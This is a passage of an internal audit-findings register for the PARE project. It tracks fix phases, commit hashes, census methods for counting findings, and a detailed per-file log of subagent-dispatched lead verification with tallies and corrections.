# Audit findings

## Status

**FIX PHASE, 2026-11-27 — the five High X-findings are FIXED. This is the
first phase of this audit that CHANGED PRODUCT CODE; every phase before it
reported and did not fix.** Three rounds, deliberately not one, because two
rows said so: round 1 `X7` (`f801c16`), round 2 `X6`+`X5` (`ec03c4b`), round 3
`X4`+`X1` (`70d751f`). Each round's regression tests were verified FAILING
against the pre-fix code before the fix landed, and each round carries one
test for the case the fix must KEEP, so no test can pass by blanking its sink.

For the suite state, run the suite rather than reading a number here: with
`PARE_TUI_HARDWARE_ENDPOINT` UNSET and `PARE_WORKERS_YAML_PATH` pointing at an
absent file, the only failures are the two pre-existing ones in
`tests/test_risk_overrides_coverage.py` — confirmed pre-existing by running
the suite against the stashed pre-fix tree, which gave the SAME two and
nothing else.

**CORRECTED 2026-11-29:** only ONE of those two is the
`ModuleNotFoundError: No module named 'pare_frida_mcp'`
(`test_readonly_frida_tools_auto_execute_under_low_floor`). The other,
`test_every_pin_matches_at_least_one_real_tool`, fails at `assert installed`
with `set()` — no worker contract package is importable in this venv at all.
**Neither is a product defect and neither means risk pins go unchecked:**
`.github/workflows/test.yml` installs the frida, static and mitm contract
packages in a dedicated step so this guard runs on every PR, and the test is
built to FAIL rather than skip without them, on the stated grounds that "an
unchecked run must not look identical to a verified one". A local `pytest` is
therefore the weaker run, by design. Gating does not depend on either test:
measured against the real `workers.yaml`, a worker advertising `low` still
gets `critical` for `frida_execute_script` and `mitm_inject_request`. **Do NOT set `PARE_TUI_HARDWARE_ENDPOINT` to a harmless-looking
dead port to make a run hermetic**: `hardware_endpoint` (`app.py:142-144`)
takes any non-empty value as the operator's explicit choice, and a dead one
makes `McpConsoleSource.start` wait on `self._ready` forever (A3). That
mistake turned a 75-second suite into a 15-minute timeout with no output.

**LOW PHASE, 2026-11-29 — 15 Lows FIXED in three batches.** Batches, not
rounds of one or two, because these are mostly false or stale COMMENT text
where the risk is a wrong rationale rather than a wrong behaviour. The 1-2
cap stays for anything behavioural.

| batch | findings | fix | audit |
|---|---|---|---|
| 1 | W1, W2, W3, W4, W5, W7 | `0b1d687` | `5f1b742` |
| 2 | W8, W9, W10, W11, W12 | `141ac60` | `3056e60` |
| 3 | W13, W14, W15, W18 | `96e9337` | `13ad4d8` |

**EVERY BATCH FOUND A FALSE SENTENCE NEXT TO THE ONE IT WAS FILED FOR, three
for three.** Batch 1: `beat()`'s payload is built outside the `try` that makes
"never raises" true, and W19 had just put a `list()` call in it -- four lines
from W4's false sentence. Batch 2: W8 says both its quoted contents are still
accurate; one had drifted, so "reproduced here" would have been a new false
claim. Batch 3: "Mounted unconditionally, like static/frida" -- frida is
`autoload: false`, and "mounted" names nothing in the code.

The rule that found all three is to re-read the WHOLE comment block, not the
cited line. Treat the remaining W-rows as undercounted as a class rather than
individually wrong: each names one defect, and the evidence so far is that a
block containing one false sentence contains another.

Four rows were also CORRECTED by re-verification rather than merely closed
(W8's content claim, W13's provenance, W14's "hard-checked", W18's count of
eleven), and one note I wrote in batch 2 was corrected in batch 3. A row is
evidence, not a finding of fact.

## What remains

**28 OPEN, 2 PARTIAL (Q12, S3), all Low.** Count it with the census note
below rather than trusting this number.

* **Behavioural** -- Q1, Q2, Q3, Q8, Q11, Q13. `Q13` is BLOCKED on an owner
  decision about retention semantics and is not startable without it.
* **Stale/false comment text** -- W16, W17, W20, W21, W22, W23, W25, W26,
  W28, W29, W30, W31, W32. Same class as the 15 above, so the block-re-read
  rule applies.
* **Config and docs** -- D1, D2, D3, D4, D7, D8.
* **Ops** -- S1, S4, S6.

**AGENT_CORE BUNDLE, one release, not four:** W16's remaining half (the
docstring still says "per active project" and PARE creates exactly one),
W17, S3's remaining half, and S6 all need an `agent_core` change. PARE's pin
is currently `@v1.13.1`. Bundling them means one pin bump instead of four --
and per W9, a pin bump is exactly the commit that silently invalidates
citations in this repo, so grep `agent_core/.*\.py:[0-9]` here as part of it.

**CENSUS NOTE, because the obvious command gets it wrong.** Grepping rows for
`FIXED` over-counts: it matches the word in ordinary prose, e.g. W23's "the
bug it fixed" and W16's "half-fixed", which silently moved both rows out of
the open set and reported 26. Match the annotation FORM instead -- `**FIXED
<date> in \`<sha>\`**` -- and reconcile against the row total, which must
equal fixed + partial + open.

**MEDIUM PHASE, 2026-11-27 — all TEN Mediums addressed: nine FIXED, one
PARTIAL.** Six rounds, each with its own suite run and most with their own
adversarial dispatch. `Q9` went first and alone because it changed how every
later round is verified: **bare `pytest` is now hermetic** and no longer
needs an environment variable passed by hand.

| round | findings | commit |
|---|---|---|
| 1 | Q9 | `05ffedd` |
| 2 | Q4, Q6 | `d8fdb23` |
| 3 | O1 | `7e34931` |
| 4 | W27, W24 | `90e172a` |
| 5 | D5, S2, S3-partial | `1e8c9e2` |
| 6 | X8 | `05c8c03` |

**THE SET WAS TWICE THE SIZE A GREP SAID IT WAS.** A first census matching
`| Medium |` found five (O1, Q4, Q6, S3, X8) and MISSED five whose severity
cell is bolded `| **Medium** |` (D5, Q9, S2, W24, W27). Third instance in
this audit of an instrument that cannot see the class it exists to measure,
and a fourth followed: a later awk census of fix STATE read S2 and W27 as
OPEN because their descriptions contain inline regexes with `|` in them,
which split the row across fields. **Census a register with a matcher that
tolerates its own markup, and verify any count against a second method.**

`S3` is PARTIAL by design: `UMask=0077` on the unit and the
`PARE_SOCKET_PATH` caveat in QUICKSTART are done, but the `chmod` at bind
and the `unlink` guard live in `agent_core/daemon.py`, which this phase does
not change. So the systemd-started daemon is covered and a hand-started one
is not — said in the unit's own comment.

Two Mediums had a FIX SHAPE that would have been wrong to transcribe, and
both are recorded on their rows: `W24`'s prescribed replacement wording
carries the undercount ("three declarative tools") that the row's own body
corrects to five, and `X8`'s "wrap at the two `add_tool_result` sites" names
two of three sites and would have put PARE's own repeat-guard nudge inside
tags the new system prompt tells the model never to obey. `Q9`'s row offers
two levers one of which hangs the suite, and `W27`'s suggested `derive_slug`
would have reported the wrong project where a hand-chosen slug is stored.
**Four of ten rows' prescriptions needed correcting at implementation time**
— the findings were right and their remedies were not, which is the argument
for re-deriving a fix from the code rather than transcribing it.

`X9` [Low] was filed during this phase, and `Q10` [Low] was repeatedly
confirmed: it fails only while a reviewer dispatch loads the box and passes
3/3 in isolation every time. `X2`, `X3` and `X6-SCOPE` are untouched and
still open.

IN PROGRESS — wave 1 (PARE repo), synthesis. Step 1 (inventory completion)
closed 2026-11-15; step 2 (per-file lead verification) is **COMPLETE: 52 of 52**
dispatches adjudicated and persisted (`pare/agent.py` task 1/5 → A1; tasks
2/5–5/5 → no findings; `pare/tui/app.py` task 1/4 → no findings — the
subagent's single CONFIRMED, the :684 broad except, was flipped to ruled
out by synthesis: first synthesis-side flip of this audit; tasks 2/4–4/4
→ no findings, all leads ruled out; `pare/tui/panes/uart.py` task 1/4 →
A2 filed (Low), 35 leads ruled out; tasks 2/4–4/4 → no findings, all
leads ruled out; `pare/tui/daemon_lifecycle.py` task 1/2 (p1+p2+p3+p4,
66 leads) and task 2/2 (p5, 76 leads) → no findings, all 142 ruled out —
the subagent's p5 F1 (the close_fds doc gap) flipped to ruled out by
synthesis: second synthesis-side flip;
`scripts/smoke_worker_commands.py` task 1/2 (p1+p2, 31 leads) → Q1 filed
(Low — the post-SIGKILL `proc.wait(timeout=5)` :240 unguarded in finally
:232), 30 ruled out; task 2/2 (p4+p5, 46 leads) → no findings, all 46
ruled out; `scripts/live_worker_lifecycle.py` (single task, 71 leads) →
no findings, all 71 ruled out; `bench/status_server.py` (single task,
68 leads) → Q2 filed (Low — `probe_heartbeat`'s second fetch :186 and
the payload parses :180–:191 sit outside every try, so a transport or
payload failure escapes collect's `except ProbeError` and the unguarded
do_GET with NO HTTP response — the kiosk then blames the local status
service), 66 ruled out; `pare/tui/panes/base.py` (single task, 56 leads) →
no findings, all 56 ruled out; `pare/commands/health.py` (single task,
50 leads) → W1 filed (Low — the :63 comment "cannot happen given the
guard above" is false: a slash-only URL (e.g. "///") passes the :55
falsy guard and `NotConfigured` is raised from inside `client.health`,
caught by the very handler the comment declares unreachable), 49 ruled
out; `pare/project_slug.py` (single task, 49 leads: p2(2)+p4(4)+p5(43))
→ no findings, all 49 ruled out; `pare/arcticbase.py` (single task,
47 leads: p1(3)+p2(2)+p4(12)+p5(30)) → no findings, all 47 ruled
out; `scripts/smoke_networked_frida.py` (single task, 47 leads:
p1(3)+p2(2)+p3(21)+p4(11)+p5(10)) → Q3 filed (Low — the poll
loop's :134 `except Exception:` keeps only `errors += 1`,
discarding exception details), 45 ruled out;
`pare/capture_store.py` (single task, 43 leads:
p2(3)+p3(11)+p4(11)+p5(18)) → no findings, all 43 ruled out;
`pare/handback.py` (single task, 43 leads: p2(2)+p5(41)) →
no findings, all 43 ruled out — the subagent's 7 mechanical
cannot_tell all resolved as consistent/TRUE by synthesis
cross-file reads (the _FAILURE_MARKERS family via agent_core
tool_factory.py:71–74 + the pin test at
test_step4_operator_surface.py:132–157; the POLL_TOOLS
spin-guard exemption via agent.py:809; the gemma grep forms via
the test_handback.py:33–48 smoke-test-1 regression)).
`pare/tui/sources/mcp_console.py` (single task, 41 leads:
p1(3)+p2(5)+p3(19)+p4(11)+p5(3)) → A3 filed (Low — `start()`'s
`await self._ready.wait()` :121 is unbounded and `_own()`'s factory call
:132 sits OUTSIDE the `try` at :133, so a factory raise never sets
`_ready`: the pane's `on_mount` → `attach()` → `start()` hangs forever and
silently — the failed owner task stays referenced via `self._owner`, so
asyncio never even emits "exception was never retrieved". NOT reachable via
the shipped path: `app.py` :456–460 constructs `McpConsoleSource` only when
`hardware_endpoint` (app.py:120–158) resolves a non-None endpoint, and
`MCPClient.__init__` (client.py:60–79) raises only on a falsy endpoint or
endpoint+command — neither possible through that construction. Reachable
via the public API (`McpConsoleSource(endpoint="").start()`) and the
documented `client_factory` test seam (:83, :88–92). Subagent filed [Q];
synthesis re-adjudicated and corrected the category to [A] — a permanent,
silent, non-self-healing hang of a long-lived async lifecycle task is
A-class availability, the "defensive gap, not live misbehavior" class of
A1/A2, not a Q-class loud/self-limiting observability gap), 40 ruled out —
11th subagent write denial; synthesis persisted the report.
`pare/commands/worker.py` (single task, 40 leads: p2(1)+p5(39)) → W2 and
W3 filed (both Low — W2: the :135–137 comment "the worker is gone from
status() afterwards" is false — `status()` (manager.py:283–298) iterates
`_registry.all()`, which `_unload_locked` (:534–568) never mutates, so the
worker is still listed post-unload (loaded=False, tool_count=0, transport
set); the resolve-before-unload is redundant, not required, and only the
comment's rationale is wrong; W3: the :169–171 comment — a realistic
spawn_failed message "is well over 100 chars on its own" — is contradicted
by measurement — the production `last_error` for the named spec-8.4 case (a
stale `command:` path) is `str(FileNotFoundError)` (manager.py:403–405,
stored verbatim :515), which measures 91–93 chars for every current
workers.yaml path; the class-prefixed 114-char form exists only in a test
fixture and in code paths the case never reaches; the footer design is
unaffected), 38 ruled out — 12th subagent write denial; synthesis persisted
the report; the RETURN's "Ruled out: 40" = 14th recorded RETURN miscount,
and its cannot_tell p5:21 became W3 under synthesis measurement.
`pare/tui/widgets/transcript.py` (single task, 36 leads:
p2(1)+p3(24)+p5(11)) → no findings, all 36 ruled out (p2 the
:236 `finally:` — the body is only `self._rewrapping = False`
:237, it propagates rather than catches; p3 all synchronous —
the file has zero async/await, every write atomic on Textual's
single event loop; p5 9 consistent + both cannot_tells resolved
TRUE: :37 reset() call sites in-file :109/:127 + app.py:380/
:833/:845, :136 RichLog renders each write once and
_render_line only crops/extends stored strips (textual
_rich_log.py:252–262, :309–320)) — 13th subagent write denial;
synthesis persisted the report; the RETURN's "Ruled out: 26
leads" (actual 36) = 15th recorded RETURN miscount.
`pare/heartbeat.py` (single task, 31 leads:
p2(2)+p3(5)+p4(2)+p5(22)) → W4 filed (Low — the :60–62 docstring
rationale "an exception here would take worker liveness down with it"
is false at HEAD: a raise out of beat() would be absorbed by the
belt-and-braces `except Exception` at agent.py:316–319 and the
`_sweep_loop` catch-all at :292–295 — only `CancelledError` stops the
loop — while the "never raises" property itself is true, enforced by
the in-file try at :73–85), 30 ruled out — 14th subagent write denial;
synthesis persisted the report; p5:21 flipped to W4 by synthesis (the
subagent resolved it "consistent" citing agent.py:316–319 — the very
counter-evidence; first synthesis-side flip INTO a finding); the
RETURN's p5 tallies (consistent=18/cannot_tell=4) are the subagent's
ADJUDICATED counts, not raw (raw 14/8/0 — the 4 non-consistencies:
3 cross-file + 1 → W4).
`pare/repeat_guard.py` (single task, 31 leads:
p2(1)+p3(8)+p5(22)) → no findings, all 31 ruled out — 15th subagent
write denial; the report was re-sent verbatim on session resume and
persisted by synthesis after re-adjudication + spot-checks; the
RETURN's p5 tallies (consistent=19/cannot_tell=2) = 16th recorded
RETURN miscount (raw measured 20/0/2 — the report's own consistent-row
list carries 20 rows; a plain count slip, no lead changed class); both
p5 cannot_tells resolved consistent cross-file by synthesis (p5:107 —
the tripped() escalation chain is the established trigger-1 call site,
agent.py:809–816; p5:121 — entry()'s sole external consumer is
agent.py:811 and a repo-wide grep finds zero `_seen`/`_Entry` access
outside repeat_guard.py).
`pare/commands/mitm.py` (single task, 30 leads:
p2(9)+p4(4)+p5(17)) → no findings, 29 ruled out + 1
cannot_tell (p5:24 — the `up` docstring claim that the
daemon prints the mitmweb UI URL on its own line: the
external pare-mitm-daemon binary is not in this repo and the
test suite mocks `_launch_daemon`, so NOT resolvable in-repo;
closed, not a finding) — 16th subagent write denial; the
report was returned in full in the RETURN and persisted by
synthesis after re-adjudication + full re-read (all 88
lines, every in-file cite verified); the RETURN's "Ruled
out: 18 leads" (actual 30) = 17th recorded RETURN miscount
(plain count slip — the report's own per-lead rulings cover
all 30; no lead changed class); the RETURN's p5 tallies
(consistent=16/cannot_tell=1) are EXACT against raw (no p5
miscount this dispatch); first recorded stale-brief-source-
description deviation — the brief's "Source under audit"
paragraph described the pre-base function-based version that
does not exist at HEAD (the class-based `Mitm(Command)` at
HEAD is the version since eb9a860/e9edf9f/1ed65c7, all
pre-audit-base 050751e — tree code-identical); no lead was
affected (30/30 at the dispatch-time quote check; the
subagent flagged the mismatch in its RETURN — its F1 — and
adjudicated against the file, not the description).
`pare/tui/session.py` (single task, 30 leads:
p2(5)+p3(4)+p4(5)+p5(16); p1 is `{"none": true}`) → no
findings, 30 ruled out (26 direct + 4 p5 cannot_tells
resolved consistent cross-file — the module docstring's
DaemonConnection claims at lines 4/6/8/105 verified
ACCURATE against the installed agent_core/client.py:
receive's "Does NOT hold _read_lock" docstring :60–62 +
lock-free loop :65–69, the helpers' `async with
self._read_lock` :93/:116/:139 with readlines :99/:124/
:147, send write-only :51–55) — 17th subagent write
denial; the report was returned in full in the RETURN and
persisted by synthesis after re-adjudication + full re-read
(all 147 lines, every in-file cite verified); the RETURN's
"Ruled out: 29 leads" (actual 30 closed) = 18th recorded
RETURN miscount (plain count slip — the report's Ruled-out
section holds 26 bullets + the F1 block's 4 resolutions =
all 30; no lead changed class); the RETURN's p5 tallies
(consistent=16/cannot_tell=0) are the subagent's
ADJUDICATED counts, not raw (raw 12/4/0 — the 4
cannot_tells resolved consistent cross-file; disclosed, not
a miscount — dispatch-28 precedent); the RETURN's single
"Confirmed" ([W][Low] over p5:4/6/8/105) is the cannot_
tell-resolution block mislabeled as a finding — the
docstring is ACCURATE (the W1–W4 class requires an in-repo
comment falsified by a direct read), reclassified non-
finding, no findings-table entry.
`pare/tools/read_vault_doc.py` (single task, 26 leads:
p2(2)+p4(1)+p5(23); p1 and p3 are `{"none": true}`) → no
findings, all 26 ruled out: p2-A:47/:50 both handlers
return JSON error strings (descriptive, not raised) per
the Tool base-class contract (agent_core/tools/base.py:
28-30) — the executor's catch-all (executor.py:130-131)
is a safety net, not the primary mechanism; p4:46 kind
"http" is GENUINE (RetrievalClient.get_document is an
httpx GET — retrieval.py:66-67, timeout 30.0, 404→
FileNotFoundError), guarded HERE :45-52 — the over-label
is `target: "computed"` (the "computed" value is the
doc_id at :41; the effect is the retrieval-service
call), instance #19 of the p4 over-label family; p5
23/23 consistent, every one verified TRUE (full re-read,
all 61 lines). 18th subagent write denial — report
returned in full in the RETURN and persisted by
synthesis after re-adjudication + full re-read (every
in-file cite verified; cross-file cites by ranged reads
of the installed agent_core). RETURN "Ruled out: 26
leads" EXACT (no RETURN miscount this dispatch); the
RETURN's p5 tallies (consistent=23/contradicted=0/
cannot_tell=0) EXACT against raw. The 6 p5 rejects
objects are wrap-span artifacts (a NEW sub-flavor vs the
not_json fragment class — line 6 spans the :5→:6 module-
docstring wrap; five line-23 rows span the :22→:23
`description` string wrap; every quote a true substring
once the adjacent string literals are dequoted/joined;
all verdict "consistent"; not lost leads, not new
leads); p1–p4 rejects 0 bytes.
`scripts/check_arcticbase_md_escaping.py` (single task,
24 leads: p2(2)+p3(5)+p5(17); p1 and p4 are `{"none":
true}`; +1 recovered p3 rejects fragment — the audit's
only true lost lead, the cap-truncated line-79
handle_starttag append, recovered into the brief and
adjudicated as a 25th lead) → no findings, all 25 ruled
out: p2-A:38/:53 both catch ImportError specifically and
sys.exit with a descriptive message — correct fail-loud
behavior for a check script (not error swallowing); p3
6/6 — the file is purely sync single-threaded (no
asyncio, no threading, no file I/O, no network, no
awaits), so the :72 constructor assignment, the
:76/:79/:83 handle_starttag appends, and the :118/:125
main-local `leaks` writes have no concurrent access
(p3:79 cited "p3:79 (recovered)"); p5 17/17 — raw
consistent=9/contradicted=0/cannot_tell=8 (EXACT against
the kept jsonl), all 9 consistent verified TRUE (full
re-read, all 147 lines), all 8 cannot_tells resolved
consistent cross-file against the sibling ArcticBase
checkout at HEAD bbf9a7e (FIRST dispatch granted it —
READ-ONLY, ranged reads only; ArcticBase is consumed,
not modified): p5:5/:6/:11 render.py:21-33 `_make_md`
(the tasklists fallback `except Exception: pass` :30-32
— ImportError ⊂ Exception, so the docstring's
"swallows the ImportError" is accurate; the :21-33
structure mirrors PARE's build_renderer :42-60),
p5:9/:10 backend/pyproject.toml:13
`mdit-py-plugins>=0.4` + render.py:27-29, p5:15/:16
MdViewer.svelte:32 unsandboxed iframe, p5:7 the forward-
looking drift statement true by construction. 19th
subagent write denial — report returned in full in the
RETURN and persisted by synthesis after re-adjudication
+ full re-read (every in-file cite) + the ArcticBase
ranged reads; RETURN "Ruled out: 25 leads" EXACT (no
RETURN miscount this dispatch); the RETURN's p5 raw
tallies (consistent=9/contradicted=0/cannot_tell=8)
EXACT against the kept jsonl. The p5 rejects file (153
not_json field-per-line fragments) reassembles 1:1
full-tuple-identical with the 17 kept leads (a
degenerate-format run recovered 2026-11-15; this pass is
one of the 29 zero-byte p5 passes) — no gap, no lost
leads, no new leads; the p3 rejects file (1 fragment)
= the lost line-79 lead, recovered as above; p1/p2/p4
rejects 0 bytes.
`pare/tui/prefs.py` (single task, 22 leads: p2(8)+
p3(1)+p4(9)+p5(4); p1 is `{"none": true}`, verified pre-
dispatch) → no findings, all 22 ruled out: p2 8/8 —
p2-A:35 FileNotFoundError → None silently (the documented
"absent" fallback, :31); p2-A:37 (OSError/
UnicodeDecodeError) and p2-A:42 (JSONDecodeError) →
warning + None (the documented "unreadable"/"corrupt"
fallbacks, :38/:43); p2-A:81 the inner `except
BaseException` unlinks the temp file and re-raises (no
hiding); p2-A:84 `except OSError: pass` around
os.unlink(:83) is cleanup-only (the outer re-raise at :86
still propagates the save failure); p2-A:87 outer `except
OSError` → warning + False, matching the :70 docstring;
p2-B:1/p2-C:1 mislabeled — line 1 is the module
docstring, the file has no async code (grep
await|create_task|async def|asyncio = 0). p3 1/1 — :72
is a local-dict write in a purely synchronous function.
p4 9/9 — every effect guarded (→ None/False + warning, or
inner-block cleanup + re-raise); p4:25 kind "env_read"
over-labeled (`env` is a Mapping parameter, not
os.environ) — instance #20 of the p4 over-label family.
p5 4/4 consistent, every one verified TRUE (full re-read,
all 90 lines). 20th subagent write denial — report
returned in full in the RETURN and persisted by
synthesis after re-adjudication + full re-read (every
in-file cite verified). RETURN "Ruled out: 21 leads" /
"All 21 leads are ruled out" = 19th recorded RETURN
miscount (the report body covers all 22 — the 4 p5
entries were parked in the subagent's Notes and moved to
Ruled-out per house style); the RETURN's p5 raw tallies
(consistent=4/contradicted=0/cannot_tell=0) EXACT
against the kept jsonl. Rejects: the p4 rejects file
(4798 bytes / 81 not_json field-per-line fragments)
reassembles 1:1 stream-order-identical (except the gate-
stamped `file` field) with the 9 kept leads — no gap, no
lost leads, no new leads; the p5 rejects file (6549
bytes / 90 not_json fragments) reassembles to 10 objects
= the 4 kept leads + 6 wrap-span extras (lines 5/6/23/
31/55/69; spans :3→:6, :5→:6, :23→:24, :31→:32, :55→:
56, :68→:69 — each quote a true substring once the
adjacent string literals are dequoted/joined; all
verdict "consistent") — not a verification gap, no lost
leads, no new leads; deferred to the step-8 manual
p5-rejects review (dispatch-32 precedent); p1/p2/p3
rejects 0 bytes.
`pare/tui/sources/fake_console.py` (single task, 22
leads: p3(17)+p5(5); p1/p2/p4 are `{"none": true}`
(15 bytes each), verified pre-dispatch) → no
findings, all 22 ruled out: p3 17/17 — the file is a
purely synchronous in-memory double: 8 `__init__`
constructor assignments (:33–:40), sync methods
feed/drop/gap/die/fail_next_read/fail_next_send
(:44/:52/:56/:64/:67/:70), and 4 `async def` bodies
(attach/status/send/read, :73/:76/:79/:85) that
contain no awaits (grep await|asyncio|Lock|thread|
Thread = 0); no await sits between any read and its
dependent write, including the :52 read-modify-write
and the :81/:87 one-shot flags (each read and
cleared in a single tuple assignment). p5 5/5 — raw
tallies over kept jsonl consistent=4/contradicted=0/
cannot_tell=1 (EXACT); :19/:20/:47/:49 all verified
TRUE (synthesis full re-read, all 108 lines); :50
cannot_tell stands — the cross-file referent
(pare_hardware_mcp/ringbuffer.py:173-182, cited
in-tree at :12-13) is absent from the repo, the
venv, and the ArcticBase checkout, and the :52 clamp
implements the stated constraint. 21st subagent
write denial — report returned in full in the RETURN
and persisted by synthesis after re-adjudication +
full 108-line re-read (every in-file cite verified;
no subagent ruling flipped). RETURN "Ruled out: 17
leads" = 20th recorded RETURN miscount (the body
covers all 22 — the 5 p5 entries were parked in the
subagent's Notes and moved to Ruled-out per house
style); the RETURN's p5 raw tallies
(consistent=4/contradicted=0/cannot_tell=1) EXACT
against the kept jsonl. Rejects: the p5 rejects file
(7913 bytes / 108 `not_json` line-fragments)
reassembles to 12 objects = the 5 kept leads (1:1
except `file`) + 7 extras — six `dropped`-bullet
sub-claims (rejects line attribution :16 ×3 and
:17 ×3, over source docstring :15–:18) + one
class-docstring claim (rejects line :30, the class
docstring at :29–:30; its raw quote line carries an
unescaped `"""`, the only object that does not
strictly re-parse); 11 consistent + 1 cannot_tell;
not a verification gap, no lost leads, no new leads;
deferred to the step-8 manual p5-rejects review
(dispatch-32 precedent); p1/p2/p3/p4 rejects 0
bytes.
`pare/tools/static_analyze.py` (single task, 21
leads: p2(1)+p4(2)+p5(18); p1/p3 are `{"none": true}`
(15 bytes each), verified pre-dispatch) → no
findings, all 21 ruled out: p2:48 + p4:45/p4:47 —
the `except RuntimeError` (:48) guards only the two
docstring-declared failure modes (job failed / poll
timeout, _http.py:81/:85); the other escapes
(httpx.HTTPStatusError from raise_for_status
_http.py:48/:54, transport errors, JSONDecodeError)
are caught and converted by the executor's catch-all
(agent_core/tools/executor.py:130-131) per the Tool
base-class contract (agent_core/tools/base.py:28-30)
→ surfaced to the operator, no crash, no silent
loss; Q2 distinguished (its escape reached an
unguarded do_GET with NO HTTP response — silent to
the kiosk); the tool is unreachable by default
(enable_apk_re_agents=False, config.py:37). p5
18/18 — raw tallies over kept jsonl
consistent=12/contradicted=0/cannot_tell=6 (EXACT);
the 12 consistent all verified TRUE (synthesis full
re-read, all 58 lines); 5 of the 6 cannot_tells
resolved TRUE cross-file via the read-only grant to
/mnt/secondary/apk-re-agents (HEAD 794844b, first
use of this checkout) against the real pipeline file
src/apk_re/coordinator/pipeline.py (findings under
the shared volume :60 and :96-:119; AGENT_NAMES
:26-:30; shared-volume→/work translate :135), 1
(p5:26, a usage recommendation) stands cannot_tell.
22nd subagent write denial — report returned in full
in the RETURN and persisted by synthesis after
re-adjudication + full 58-line re-read (every
in-file cite verified; no subagent ruling flipped).
RETURN "Ruled out: 9 leads" = 21st recorded RETURN
miscount (the body covers all 21 — the 12 consistent
p5 entries were parked in the subagent's Notes and
moved to Ruled-out per house style); the RETURN's p5
raw tallies (consistent=12/contradicted=0/
cannot_tell=6) EXACT against the kept jsonl. Rejects:
the p5 rejects file (12065 bytes / 171 `not_json`
line-fragments) reassembles to 19 objects = the 18
kept leads (1:1 stream-order-identical, no `file`) +
1 extra (rejects line 22, a description claim whose
quote carries a spurious `"""` → gate-fail;
subsumed by the kept p5:23 lead); not a
verification gap, no lost leads, no new leads;
deferred to the step-8 manual p5-rejects review
(dispatch-32 precedent); p1/p2/p3/p4 rejects 0
bytes.
`pare/tools/_http.py` (single task, 21 leads: 20 kept
— p1(5)+p4(3)+p5(12) — plus 1 RECOVERED pre-dispatch
from the p1 rejects file; p2/p3 are `{"none": true}`
(15 bytes each), verified pre-dispatch) → no
findings, all 21 ruled out. The recovered lead is a
real `await asyncio.sleep(poll_interval_s)` cited at
:88 when the statement is at :89 — the citation gate
correctly rejected an unverifiable citation, so the
lead was dispatched as p1-rec:89 rather than left to
the step-8 review. p1 is a 5-of-5 kind over-label:
not one p1 lead cites a wait (:61/:62 parameter
defaults, :70 arithmetic, :84 the deadline test, :37
the line that SETS the 30 s httpx bound) — the file's
only real wait is the one the gate rejected. p4:37 is
zero-I/O construction; the real effects :44/:53 are
LOUD, not guarded — `raise_for_status()` (:48/:54)
RAISES, transport errors propagate, and both escape
to the executor catch-all (executor.py:130-131, the
dispatch-36 mechanism) and surface to the operator.
p5 12/12 — raw tallies over the kept jsonl
consistent=11/contradicted=0/cannot_tell=1; the 11
consistent all verified TRUE, and the single
cannot_tell (p5:26, the JobResult docstring) STANDS —
the claim is about what the type means to its
callers, which this file cannot settle. 23rd subagent
write denial — report returned in full in the RETURN
and persisted by synthesis. TWO RETURN corrections:
the p5 tally was reported 10/0/2 against a measured
11/0/1 (p5:33 is `consistent` in the jsonl, and the
RETURN's own Ruled-out line rules it out AS
consistent, contradicting its own Notes) = 22nd
recorded RETURN miscount; and "Ruled out: 21" covers
20 in the body, with p5:26 left in Notes only (moved
to Ruled-out per house style). No subagent ruling
flipped. The brief's LIFECYCLE question went
unanswered in the RETURN and was resolved by
synthesis: the httpx.AsyncClient is built ONCE per
daemon process (`pare/agent.py:171-172`) and
`close()` (:39-40) has no caller in `pare/` — one
unclosed connection pool per process, released at
exit, behind a default-off integration; recorded as
an observation, below the finding bar. Rejects: the
p5 rejects file (7804 bytes / 108 `not_json`
line-fragments) reassembles to exactly the 12 kept
leads, 1:1, zero extras and zero unparsed tail — no
lost leads; p2/p3/p4 rejects 0 bytes, and the p1
rejects file is the 1 recovered lead above.
`pare/tools/publish_finding.py` (single task, 19
leads: 17 kept — p2(2)+p4(6)+p5(9) — plus 2 RECOVERED
pre-dispatch from the p5 rejects via reflow.py; p1/p3
are `{"none": true}` (15 bytes each)) → no findings,
all 19 ruled out. FIRST dispatch to carry
reflow-resolved leads: p5-rec:38-39 (quote spans two
adjacent string literals in `description`) and
p5-rec:83-85 (quote spans a multi-line `#` comment),
both consistent and TRUE. Both except clauses convert
to the `{"status": "error", "reason": ...}` shape
(`_err`, :97) rather than raising, and the hierarchies
they depend on were verified by synthesis:
ProjectSlugError covers NoProjectError and
InvalidStoredSlugError (project_slug.py:45/:49/:53),
and ArcticBaseError covers all FIVE subclasses
(arcticbase.py:49/:53/:57/:61/:65) — so nothing from
either layer escapes. p4 4-of-6 kind over-label
(:65/:68/:69 local computation and a marker-file read;
:78 zero-network construction); the only real effects
are :80/:81, both inside the :82 handler. p5 9/9
consistent, zero cannot_tell, so no cross-file
promotion was needed. 24th subagent write denial —
report returned in full and persisted by synthesis.
COUNTS CLEAN: "Ruled out: 19" matches the body and the
p5 tally is EXACT — the first dispatch since 32 with
no RETURN miscount. Two synthesis corrections, neither
changing a ruling: the RETURN enumerated FOUR
ArcticBaseError subclasses while adjudicating the
:83-85 comment that says "five candidates" (it omitted
`ContentTooLarge`, arcticbase.py:61 — content right,
enumeration loose, same class as dispatch 36's `:36`
AGENT_NAMES cite); and its "finding not lost" wording
overstates the code — a finding that fails to publish
is REPORTED (with the failing class named via
`type(exc).__name__`), not retried and not spooled,
which is the documented posture (config.py:44-48), not
a defect.
`pare/commands/_frida.py` (single task, 17 leads: 16
kept — p2(1)+p5(15) — plus 1 RECOVERED pre-dispatch
from the p5 rejects via reflow.py; p1/p3/p4 are
`{"none": true}` (15 bytes each)) → no findings, all
17 ruled out, AFTER THE AUDIT'S THIRD SYNTHESIS-SIDE
FLIP. The subagent filed F1 [W][Low] against the
`unavailable` docstring (:23, "enforcement stays in
RiskAwareToolPool.call_tool"), arguing the
unavailability check is local to :45-47. Flipped to
ruled out on three grounds: (a) the lead's `claim`
field paraphrases the quote NARROWLY — it inserts "of
the unavailability status", which the docstring does
not say — and the subagent adjudicated the paraphrase
(see the new artifact class in Inventory quality);
(b) the sentence is inherited VERBATIM from the helper
it wraps, agent_core `WorkerManager.unavailable_reason`
("Advisory only — enforcement stays at
RiskAwareToolPool.call_tool"); (c) it is true on the
plain reading, verified end to end — `unavailable()`
enforces nothing, while the pool gates
(risk_pool.py:504), prompts (:511-521) and hard-fails a
specless worker at `client_pool._ensure_connected`
(`raise KeyError(f"no worker named {worker!r} in this
pool")`). All 8 cannot_tell claims were resolved
cross-file, 8 of 8 — the best rate of any dispatch —
and synthesis re-verified every agent_core cite rather
than inheriting it, extending two: p5:26's "fails with
KeyError" half (the subagent checked only the
approval-prompt half; the docstring is accurate down to
